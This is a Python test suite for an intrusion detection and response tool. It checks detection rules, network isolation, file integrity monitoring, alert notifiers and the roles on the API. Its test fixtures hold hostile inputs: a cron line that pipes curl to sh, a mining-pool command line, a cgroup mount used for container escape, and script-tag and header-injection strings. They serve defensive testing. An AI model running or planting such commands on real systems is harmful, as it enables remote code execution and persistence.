import http.server
import json
import os
import socketserver
import tempfile
import threading
import time
import unittest
import urllib.error
import urllib.request
from pathlib import Path
from unittest import mock

import yaml

from ebpf_guard import response
from ebpf_guard.auth import AuthManager, required_role
from ebpf_guard.authlog import AuthLogWatcher
from ebpf_guard.engine import GuardEngine
from ebpf_guard.fim import FileIntegrityMonitor
from ebpf_guard.integrations import WebhookNotifier
from ebpf_guard.policy import PolicyManager
from ebpf_guard.sensors.procmon import RANSOM_FRAGMENTS
from ebpf_guard.server.api import start_server_background
from ebpf_guard.threat_feed import ThreatFeedUpdater, parse_feed


def make_engine(td, **settings):
    eng = GuardEngine(policy_path=f"{td}/p.yaml", db_path=f"{td}/t.db", log_path=f"{td}/a.jsonl", console_alerts=False)
    if settings:
        eng.policy.update_settings(settings)
    return eng


def rule_ids(eng, ev):
    return {a["rule"] for a in eng.rule_engine.evaluate_event(ev)}


def ev(**kw):
    base = {"sensor": "execve", "pid": 4000, "ppid": 1, "uid": 1000, "euid": 1000, "comm": "x", "pcomm": "bash",
            "fname": "", "args": "", "container": False, "container_runtime": "host", "simulated": True}
    base.update(kw)
    return base


class TestNewRules(unittest.TestCase):
    def setUp(self):
        self.td = tempfile.TemporaryDirectory()
        self.eng = make_engine(self.td.name)

    def tearDown(self):
        self.eng.stop()
        self.td.cleanup()

    def test_cryptominers(self):
        self.assertIn("cryptominer_process", rule_ids(self.eng, ev(fname="/tmp/.x/xmrig")))
        self.assertIn("cryptominer_cmdline", rule_ids(self.eng, ev(fname="/bin/sh", args="./a -o stratum+tcp://pool.x:3333 -u w")))
        self.assertNotIn("cryptominer_process", rule_ids(self.eng, ev(fname="/usr/bin/xmrig-docs.sh/ls")))
        self.assertIn("cryptominer_pool_connection", rule_ids(self.eng, ev(sensor="connect", dst_ip="8.8.8.8", dst_port=3333)))
        self.assertNotIn("cryptominer_pool_connection", rule_ids(self.eng, ev(sensor="connect", dst_ip="10.0.0.5", dst_port=3333)))

    def test_persistence_and_services(self):
        self.assertIn("service_persistence_exec", rule_ids(self.eng, ev(fname="/usr/bin/crontab", pcomm="nginx")))
        self.assertNotIn("service_persistence_exec", rule_ids(self.eng, ev(fname="/usr/bin/crontab", pcomm="bash")))

    def test_fim_categories_are_exclusive(self):
        base = dict(sensor="fim", fname="/etc/x")
        self.assertEqual(rule_ids(self.eng, ev(category="canary", **base)) & {"ransomware_canary_tampered", "fim_tampering", "persistence_file_change"}, {"ransomware_canary_tampered"})
        self.assertEqual(rule_ids(self.eng, ev(category="persistence", **base)) & {"ransomware_canary_tampered", "fim_tampering", "persistence_file_change"}, {"persistence_file_change"})
        self.assertEqual(rule_ids(self.eng, ev(category="integrity", **base)) & {"ransomware_canary_tampered", "fim_tampering", "persistence_file_change"}, {"fim_tampering"})

    def test_ransomware_ssh_and_escape(self):
        self.assertIn("ransomware_artifacts", rule_ids(self.eng, ev(sensor="openat", fname="/srv/a/doc.docx.lockbit")))
        self.assertNotIn("ransomware_artifacts", rule_ids(self.eng, ev(sensor="openat", fname="/srv/a/doc.docx")))
        self.assertIn("ssh_bruteforce", rule_ids(self.eng, ev(sensor="auth", comm="sshd", dst_ip="1.2.3.4")))
        self.assertIn("container_escape_tooling", rule_ids(self.eng, ev(fname="/usr/bin/nsenter", container=True)))
        self.assertNotIn("container_escape_tooling", rule_ids(self.eng, ev(fname="/usr/bin/nsenter", container=False)))
        self.assertIn("container_escape_args", rule_ids(self.eng, ev(fname="/bin/mount", args="mount -t cgroup -o rdma cgroup /tmp/c", container=True)))

    def test_procmon_markers_cover_the_rule(self):
        rule = next(r for r in self.eng.policy.get_policy()["rules"] if r["id"] == "ransomware_artifacts")
        for frag in rule["match"]["path_contains"]:
            self.assertIn(frag, RANSOM_FRAGMENTS)


class TestPolicyMigration(unittest.TestCase):
    def test_old_policy_receives_new_rules_and_keeps_customizations(self):
        with tempfile.TemporaryDirectory() as td:
            path = Path(td) / "p.yaml"
            fresh = PolicyManager(str(path))
            data = fresh.get_policy()
            data["rules"] = [r for r in data["rules"] if r["id"] in ("service_spawned_shell",)]
            data["rules"][0]["score"] = 11  # personalizacion del usuario
            path.write_text(yaml.safe_dump(data))
            pm = PolicyManager(str(path))
            ids = {r["id"] for r in pm.get_policy()["rules"]}
            self.assertIn("cryptominer_process", ids)
            self.assertEqual(next(r for r in pm.get_policy()["rules"] if r["id"] == "service_spawned_shell")["score"], 11)


class TestDryRun(unittest.TestCase):
    def test_dryrun_records_would_have_and_touches_nothing(self):
        with tempfile.TemporaryDirectory() as td:
            eng = make_engine(td, mode="dryrun")
            with mock.patch.object(response, "kill_process") as k, mock.patch.object(response, "pause_process") as p:
                eng.run_simulation("web_rce", delay_s=0)
                k.assert_not_called()
                p.assert_not_called()
            alerts = eng.storage.list_alerts()
            self.assertTrue(any(a["action"].startswith("would_") for a in alerts))
            self.assertFalse(any("simulated_killed" == a["action"] for a in alerts))
            self.assertTrue(eng.storage.get_dryrun_summary())
            eng.stop()

    def test_enforce_still_acts(self):
        with tempfile.TemporaryDirectory() as td:
            eng = make_engine(td, mode="enforce")
            eng.run_simulation("web_rce", delay_s=0)
            self.assertTrue(any(a["action"] == "simulated_killed" for a in eng.storage.list_alerts()))
            eng.stop()


class TestIsolation(unittest.TestCase):
    def setUp(self):
        response._isolated_ns.clear()

    def test_host_netns_is_protected(self):
        with mock.patch("shutil.which", return_value="/usr/bin/x"), \
             mock.patch.object(response, "_netns_id", return_value="net:[1]"), \
             mock.patch.object(response, "_run_in_netns") as run:
            self.assertEqual(response.isolate_network(4242), "host_network_protected")
            run.assert_not_called()

    def test_isolate_and_undo(self):
        ok = mock.Mock(returncode=0, stderr="")
        ids = lambda pid: "net:[9]" if pid == 4242 else "net:[1]"  # noqa: E731
        with mock.patch("shutil.which", return_value="/usr/bin/x"), \
             mock.patch.object(response, "_netns_id", side_effect=ids), \
             mock.patch.object(response, "_run_in_netns", return_value=ok) as run:
            self.assertEqual(response.isolate_network(4242), "isolated")
            self.assertEqual(run.call_count, 8)  # 4 reglas IPv4 + 4 IPv6
            self.assertIn(4242, response._isolated_ns)
            run.reset_mock()
            self.assertEqual(response.unisolate_network(4242), "unisolated")
            self.assertTrue(all("-D" in c.args[2] for c in run.call_args_list))
            self.assertNotIn(4242, response._isolated_ns)

    def test_rollback_on_failure_and_unavailable(self):
        bad = mock.Mock(returncode=1, stderr="boom")
        good = mock.Mock(returncode=0, stderr="")
        with mock.patch("shutil.which", return_value="/usr/bin/x"), \
             mock.patch.object(response, "_netns_id", side_effect=lambda pid: "net:[9]" if pid == 4242 else "net:[1]"), \
             mock.patch.object(response, "_run_in_netns", side_effect=[good, bad, good, good]) as run:
            self.assertEqual(response.isolate_network(4242), "isolate_failed")
            self.assertTrue(any("-D" in c.args[2] for c in run.call_args_list))  # deshizo lo aplicado
        with mock.patch("shutil.which", return_value=None):
            self.assertEqual(response.isolate_network(4242), "isolate_unavailable")

    def test_simulated_and_protected(self):
        rc = response.ResponseController()
        self.assertEqual(rc.execute("isolate", pid=5000, simulated=True), "simulated_isolated")
        self.assertEqual(response.isolate_network(1), "protected_pid")


class TestAuthLogAndFim(unittest.TestCase):
    LINE = "Dec 10 10:00:01 srv sshd[1]: Failed password for root from 203.0.113.9 port 4000 ssh2"

    def watcher(self, **cfg):
        events = []
        w = AuthLogWatcher(events.append, lambda: {"threshold": 8, "window_seconds": 60, **cfg})
        return w, events

    def test_threshold_window_and_per_ip(self):
        w, events = self.watcher()
        for i in range(7):
            w.feed_line(self.LINE, now_ts=100 + i)
        self.assertEqual(events, [])
        w.feed_line(self.LINE, now_ts=108)
        self.assertEqual(len(events), 1)
        self.assertEqual(events[0]["dst_ip"], "203.0.113.9")
        # otra IP no se mezcla; intentos espaciados fuera de ventana no suman
        w2, ev2 = self.watcher()
        for i in range(10):
            w2.feed_line(self.LINE, now_ts=1000 + i * 30)
        self.assertEqual(ev2, [])

    def test_tails_a_file(self):
        with tempfile.TemporaryDirectory() as td:
            path = Path(td) / "auth.log"
            path.write_text("")
            w, events = self.watcher(path=str(path), threshold=3)
            w.start()
            time.sleep(0.3)
            with open(path, "a") as f:
                for _ in range(3):
                    f.write(self.LINE + "\n")
            for _ in range(30):
                if events:
                    break
                time.sleep(0.2)
            w.stop()
            self.assertEqual(len(events), 1)

    def test_canary_and_persistence_events(self):
        with tempfile.TemporaryDirectory() as td:
            got = []
            canary = f"{td}/datos/.respaldo.docx"
            cron_dir = f"{td}/etc/cron.d"
            os.makedirs(cron_dir)
            fim = FileIntegrityMonitor(got.append, paths=[cron_dir], canary_paths=[canary])
            fim.set_canaries([canary])
            self.assertTrue(os.path.exists(canary))
            fim.capture_baseline()
            Path(canary).write_bytes(b"cifrado!")
            Path(f"{cron_dir}/evil").write_text("* * * * * root curl x|sh")
            fim.scan_once()
            cats = {(e["category"], e["change_type"]) for e in got}
            self.assertIn(("canary", "modified"), cats)
            self.assertIn(("persistence", "created"), cats)


def _serve(handler_cls):
    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), handler_cls)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


class TestNotifiers(unittest.TestCase):
    def test_telegram_whatsapp_email_and_throttle(self):
        seen = []

        class H(http.server.BaseHTTPRequestHandler):
            def do_POST(self):
                body = self.rfile.read(int(self.headers.get("Content-Length", 0))).decode()
                seen.append((self.path, self.headers.get("Authorization", ""), body))
                self.send_response(200)
                self.end_headers()
                self.wfile.write(b"{}")

            def log_message(self, *a):
                pass

        http_srv = _serve(H)
        mails = []

        class SMTP(socketserver.StreamRequestHandler):
            def handle(self):
                self.wfile.write(b"220 fake\r\n")
                data = False
                buf = []
                for raw in self.rfile:
                    line = raw.decode()
                    if data:
                        if line == ".\r\n":
                            mails.append("".join(buf))
                            data = False
                            self.wfile.write(b"250 queued\r\n")
                        else:
                            buf.append(line)
                        continue
                    cmd = line[:4].upper()
                    if cmd in ("EHLO", "HELO"):
                        self.wfile.write(b"250 fake\r\n")
                    elif cmd == "DATA":
                        data = True
                        self.wfile.write(b"354 go\r\n")
                    elif cmd == "QUIT":
                        self.wfile.write(b"221 bye\r\n")
                        return
                    else:
                        self.wfile.write(b"250 ok\r\n")

        smtp = socketserver.ThreadingTCPServer(("127.0.0.1", 0), SMTP)
        threading.Thread(target=smtp.serve_forever, daemon=True).start()
        base = f"http://127.0.0.1:{http_srv.server_address[1]}"
        cfg = {"telegram_chat_id": "123", "telegram_api_base": base, "whatsapp_to": "+573001112233", "whatsapp_from": "+14155238886",
               "twilio_account_sid": "ACtest", "twilio_api_base": base, "email_to": "jefe@x.co", "smtp_host": "127.0.0.1",
               "smtp_port": smtp.server_address[1], "smtp_starttls": False, "email_from": "g@x.co", "throttle_seconds": 60}
        alert = {"alert_id": "a1", "rule": "cryptominer_process", "title": "Minero\nSubject: x", "severity": "critical", "exec": "/tmp/xmrig", "pid": 9}
        n = WebhookNotifier(get_cfg=lambda: cfg)
        with mock.patch.dict(os.environ, {"TELEGRAM_BOT_TOKEN": "tok123", "TWILIO_AUTH_TOKEN": "secret"}):
            first = n.dispatch_now(alert, cfg)
            second = n.dispatch_now(alert, cfg)
        for srv in (http_srv, smtp):
            srv.shutdown()
            srv.server_close()
        self.assertTrue(all(first[k].startswith("ok") for k in ("telegram", "whatsapp", "email")), first)
        self.assertTrue(all("omitido" in second[k] for k in ("telegram", "whatsapp", "email")), second)
        paths = [p for p, _, _ in seen]
        self.assertIn("/bottok123/sendMessage", paths)
        self.assertTrue(any(p.endswith("/Accounts/ACtest/Messages.json") and a.startswith("Basic ") for p, a, _ in seen))
        self.assertEqual(len(mails), 1)
        self.assertNotIn("\nSubject: x\n", mails[0].split("\n\n")[0])  # sin inyeccion de cabeceras

    def test_missing_secrets_do_not_crash(self):
        n = WebhookNotifier(get_cfg=lambda: {})
        with mock.patch.dict(os.environ, {}, clear=True):
            res = n.dispatch_now({"rule": "r", "severity": "high"}, {"telegram_chat_id": "1", "whatsapp_to": "+57"})
        self.assertTrue(all(v.startswith("error") for v in res.values()))


class TestStreamDoesNotLeakSecrets(unittest.TestCase):
    def test_policy_updates_carry_no_policy(self):
        with tempfile.TemporaryDirectory() as td:
            eng = make_engine(td, webhooks={"enabled": True, "slack_url": "https://hooks.example/SECRET"})
            q = eng.subscribe()
            eng._publish("policy_updated", eng.policy.get_policy())
            msg = q.get_nowait()
            self.assertEqual(msg["data"], {"updated": True})
            self.assertNotIn("SECRET", json.dumps(msg))
            eng.stop()


class TestFeeds(unittest.TestCase):
    def test_parse_feed(self):
        text = "# c\n1.2.3.4\n10.0.0.1\n8.8.8.8 # inline\n::1\nbasura\n;x\n127.0.0.1\n"
        self.assertEqual(parse_feed(text), {"1.2.3.4", "8.8.8.8"})

    def test_update_keeps_old_entries_when_a_feed_fails_and_matches_events(self):
        calls = {"n": 0}

        def fetch(url):
            calls["n"] += 1
            if "bad" in url and calls["n"] > 2:
                raise OSError("down")
            return "1.2.3.4\n" if "good" in url else "5.6.7.8\n"

        cfg = {"enabled": True, "feeds": [{"name": "good", "url": "http://good"}, {"name": "bad", "url": "http://bad"}]}
        up = ThreatFeedUpdater(lambda: cfg, fetcher=fetch)
        up.update_once()
        self.assertEqual(set(up.get_ips()), {"1.2.3.4", "5.6.7.8"})
        status = up.update_once()
        self.assertEqual(set(up.get_ips()), {"1.2.3.4", "5.6.7.8"})  # se conserva lo del feed caido
        self.assertTrue(any(f["error"] for f in status["feeds"]))
        with tempfile.TemporaryDirectory() as td:
            eng = make_engine(td)
            eng.rule_engine.intel.feed_ips = up.get_ips
            res = eng.process_event(ev(sensor="connect", dst_ip="1.2.3.4", dst_port=443, fname="/usr/bin/curl", comm="curl"))
            self.assertIn("ioc_match", {a["rule"] for a in res["alerts"]})
            eng.stop()


class Harness(unittest.TestCase):
    def start_central(self):
        self.td = tempfile.TemporaryDirectory()
        self.addCleanup(self.td.cleanup)
        root = Path(self.td.name)
        self.central = make_engine(str(root))
        self.auth = AuthManager(str(root / "users.yaml"))
        self.tok = {
            "agent": self.auth.add_user("sucursal-norte", "agent", tenant="acme"),
            # Los usuarios nominales ven solo su tenant: en este harness todos
            # son de "acme" para que las pruebas de la central sigan viendo sus alertas.
            "viewer": self.auth.add_user("v1", "viewer", tenant="acme"),
            "analyst": self.auth.add_user("a1", "analyst", tenant="acme"),
            "admin": self.auth.add_user("adm", "admin", tenant="acme"),
        }
        self.srv, _ = start_server_background(self.central, host="127.0.0.1", port=0, auth=self.auth)
        self.addCleanup(lambda: (self.srv.shutdown(), self.srv.server_close(), self.central.stop()))
        self.base = f"http://127.0.0.1:{self.srv.server_address[1]}"

    def req(self, path, method="GET", body=None, role=None):
        headers = {"Content-Type": "application/json", "Authorization": f"Bearer {self.tok[role]}"}
        data = None if method == "GET" else json.dumps(body or {}).encode()
        r = urllib.request.Request(f"{self.base}{path}", data=data, method=method, headers=headers)
        try:
            with urllib.request.urlopen(r, timeout=5) as resp:
                raw = resp.read().decode("utf-8", "replace")
                return resp.status, resp.headers, raw
        except urllib.error.HTTPError as exc:
            return exc.code, exc.headers, exc.read().decode("utf-8", "replace")


class TestCentral(Harness):
    def test_agent_forwards_and_identity_is_server_side(self):
        self.start_central()
        agent_td = tempfile.TemporaryDirectory()
        self.addCleanup(agent_td.cleanup)
        agent = make_engine(agent_td.name, agent_name="srv-web-1", tenant="acme",
                            central={"enabled": True, "url": self.base, "api_key": self.tok["agent"]})
        self.addCleanup(agent.stop)
        agent.run_simulation("web_rce", delay_s=0)
        for _ in range(40):
            if self.central.storage.list_alerts():
                break
            time.sleep(0.15)
        items = self.central.storage.list_alerts()
        self.assertTrue(items)
        self.assertTrue(all(a["agent"] == "sucursal-norte" and a["tenant"] == "acme" and a["remote"] for a in items))

    def test_roles_around_ingest_and_spoofing(self):
        self.start_central()
        alert = {"alert_id": "z1", "rule": "r", "severity": "high", "ts": "2026-12-10T10:00:00", "agent": "evil", "tenant": "otro", "pid": 4321}
        self.assertEqual(self.req("/api/ingest", "POST", {"alert": alert}, role="viewer")[0], 403)
        self.assertEqual(self.req("/api/alerts", role="agent")[0], 403)
        st, _, raw = self.req("/api/ingest", "POST", {"alert": alert}, role="agent")
        self.assertEqual(st, 201)
        stored = self.central.storage.get_alert(json.loads(raw)["alert_id"])
        self.assertEqual((stored["agent"], stored["tenant"]), ("sucursal-norte", "acme"))
        self.assertEqual(self.req("/api/ingest", "POST", {"alert": {"rule": "r", "severity": "x"}}, role="agent")[0], 400)
        # una accion sobre una alerta remota JAMAS debe tocar un pid local
        with mock.patch.object(response, "kill_process") as k:
            st, _, _ = self.req(f"/api/alerts/{stored['alert_id']}/action", "POST", {"action": "kill"}, role="analyst")
            self.assertEqual(st, 409)
            k.assert_not_called()
        self.assertEqual(self.req(f"/api/alerts/{stored['alert_id']}/forensics", "POST", {}, role="analyst")[0], 409)
        st, _, raw = self.req("/api/agents", role="viewer")
        self.assertEqual(json.loads(raw)["items"][0]["agent"], "sucursal-norte")

    def test_required_role_for_new_routes(self):
        self.assertEqual(required_role("POST", "/api/ingest"), "agent")
        self.assertEqual(required_role("GET", "/api/report"), "analyst")
        self.assertEqual(required_role("GET", "/api/compliance"), "analyst")
        self.assertEqual(required_role("POST", "/api/feeds/update"), "admin")


class TestReports(Harness):
    def test_report_and_compliance_endpoints(self):
        self.start_central()
        self.central.storage.insert_alert({"alert_id": "x1", "ts": "2099-01-01T00:00:00", "rule": "r", "title": "<script>alert(1)</script>",
                                           "severity": "critical", "status": "open", "action": "observed", "agent": "srv<b>",
                                           "tenant": "acme"})  # mismo tenant que los usuarios del harness
        self.assertEqual(self.req("/api/report?format=html", role="viewer")[0], 403)
        st, headers, body = self.req("/api/report?format=html&days=7", role="analyst")
        self.assertEqual(st, 200)
        self.assertIn("text/html", headers["Content-Type"])
        self.assertNotIn("<script>alert(1)</script>", body)
        self.assertIn("&lt;script&gt;", body)
        st, _, raw = self.req("/api/report?format=json", role="analyst")
        self.assertEqual(json.loads(raw)["data"]["total"], 1)
        st, _, raw = self.req("/api/compliance?format=json", role="analyst")
        data = json.loads(raw)
        self.assertGreater(len(data["controls"]), 10)
        self.assertIn("No certifica", data["disclaimer"])
        access = next(c for c in data["controls"] if c["id"] == "A.5.15 / A.8.2")
        self.assertEqual(access["status"], "ok")
        # El informe semanal en PDF es un formato valido (requiere reportlab).
        try:
            import reportlab  # noqa: F401
            has_pdf = True
        except ImportError:
            has_pdf = False
        st, headers, body = self.req("/api/report?format=pdf", role="analyst")
        if has_pdf:
            self.assertEqual(st, 200)
            self.assertIn("application/pdf", headers["Content-Type"])
            self.assertTrue(body.startswith("%PDF-"))
        else:
            self.assertEqual(st, 400)


if __name__ == "__main__":
    unittest.main()
